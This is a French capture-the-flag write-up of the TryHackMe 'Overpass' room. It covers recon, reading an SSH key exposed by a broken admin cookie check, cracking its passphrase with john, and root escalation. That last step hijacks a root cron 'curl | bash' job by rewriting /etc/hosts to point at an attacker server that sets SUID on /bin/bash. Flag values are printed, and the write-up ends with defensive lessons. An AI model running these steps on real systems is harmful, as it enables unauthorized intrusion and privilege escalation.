# TryHackMe — Overpass

| | |
|---|---|
| **Room** | [Overpass](https://tryhackme.com/room/overpass) |
| **OS** | Linux |
| **Ports** | 22/tcp (OpenSSH 8.2p1), 80/tcp (Go net/http) |
| **Objectif** | `user.txt` et `root.txt` |
| **Statut** | Terminé (user + root) |

## Contexte

« What happens when a group of broke Computer Science students try to make a password manager? »

La cible héberge **Overpass**, un gestionnaire de mots de passe. Le code source (Go) et les binaires sont téléchargeables sur le site. Le code chiffre les mots de passe avec **ROT47**, décrit ironiquement comme « Military Grade ».

## 1. Reconnaissance

```bash
nmap -Pn -sT -sV -T4 --top-ports 1000 <IP>
```

Résultat :

```
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu
80/tcp open  http    Golang net/http server
```

## 2. Énumération web

Pages et ressources trouvées :

- `/` : présentation d'Overpass
- `/aboutus/` : équipe (Ninja, Pars, Szymex, Bee, MuirlandOracle)
- `/downloads/` : binaires (Windows, Linux, macOS…) et **code source**
- `/downloads/src/overpass.go` : code source Go → chiffrement **ROT47** des mots de passe dans `~/.overpass`
- `/admin/` : zone administrateur (formulaire de connexion, POST `/api/login`, cookie `SessionToken`)

Point clé : la page `/admin/` est servie par le serveur Go **sans vérification réelle du cookie** `SessionToken`. La réponse contient la clé SSH privée chiffrée de **James**, avec le message de Paradox :

> « Since you keep forgetting your password, James, I've set up SSH keys for you. If you forget the password for this, crack it yourself. … we really need to talk about this "Military Grade" encryption. »

```bash
curl -s -H 'Cookie: SessionToken=x' http://<IP>/admin/ \
  | awk '/BEGIN RSA PRIVATE KEY/,/END RSA PRIVATE KEY/' > james.key
```

## 3. Cassage de la phrase de passe de la clé

```bash
python3 /usr/share/john/ssh2john.py james.key > james.hash
john --wordlist=/usr/share/wordlists/rockyou.txt james.hash
john --show james.hash
```

Résultat : mot de passe de la clé = **`james13`**

Déverrouillage de la clé :

```bash
cp james.key james_dec.key
ssh-keygen -p -P 'james13' -N '' -f james_dec.key
chmod 600 james_dec.key
```

## 4. Accès utilisateur — `user.txt`

```bash
ssh -i james_dec.key james@<IP>
id
cat ~/user.txt
```

- `uid=1001(james)`
- **`user.txt` : `thm{65c1aaf000506e56996822c6281e6bf7}`**

Indices utiles dans le home de James :

- `~/todo.txt` mentionne le script de build automatique
- `~/.overpass` contient le fichier de mots de passe encodé en ROT47

## 5. Élévation de privilèges — `root.txt`

Le crontab root exécute chaque minute :

```cron
* * * * * root curl overpass.thm/downloads/src/buildscript.sh | bash
```

Deux points faibles :

1. `/etc/hosts` est **modifiable par tous** (`-rw-rw-rw-`), et `overpass.thm` y pointe vers `127.0.0.1`.
2. La tâche root télécharge et exécute un script sans vérification.

Exploitation :

1. Sur la machine attaquante, créer `www/downloads/src/buildscript.sh` :

```bash
#!/bin/bash
cat /root/root.txt > /tmp/root.txt
chmod 666 /tmp/root.txt
chmod u+s /bin/bash
```

2. Servir le fichier sur le port 80 :

```bash
python3 -m http.server 80 --bind 0.0.0.0 --directory www
```

3. Rediriger `overpass.thm` vers l'attaquant (écrasement direct de `/etc/hosts`, car `sed -i` échoue : `/etc` n'est pas inscriptible, mais le fichier l'est) :

```bash
sed 's/^127.0.0.1 overpass.thm/<IP_ATTAQUANT> overpass.thm/' /etc/hosts > /etc/hosts.new && cat /etc/hosts.new > /etc/hosts
```

4. Attendre la minute suivante, puis lire le flag :

```bash
cat /tmp/root.txt
```

- **`root.txt` : `thm{7f336f8c359dbac18d54fdd64ea753bb}`**

## 6. Nettoyage (laboratoire)

```bash
cp /tmp/hosts.bak /etc/hosts      # restauration
rm -f /tmp/root.txt /tmp/hosts.bak
chmod u-s /bin/bash                # retrait du SUID
```

## Flags

| Flag | Valeur |
|---|---|
| user.txt | `thm{65c1aaf000506e56996822c6281e6bf7}` |
| root.txt | `thm{7f336f8c359dbac18d54fdd64ea753bb}` |

## Leçons / correctifs

- Ne jamais exposer de clés privées dans une page, même authentifiée.
- Vérifier réellement les sessions côté serveur (ne pas se fier à la simple présence d'un cookie).
- Protéger les clés privées avec une phrase de passe robuste.
- Les fichiers de configuration critiques (`/etc/hosts`) ne doivent pas être inscriptibles par les utilisateurs.
- Une tâche root ne doit pas exécuter un script récupéré par HTTP sans intégrité ni source de confiance.
- Le chiffrement « maison » (ROT47) n'est pas du chiffrement.
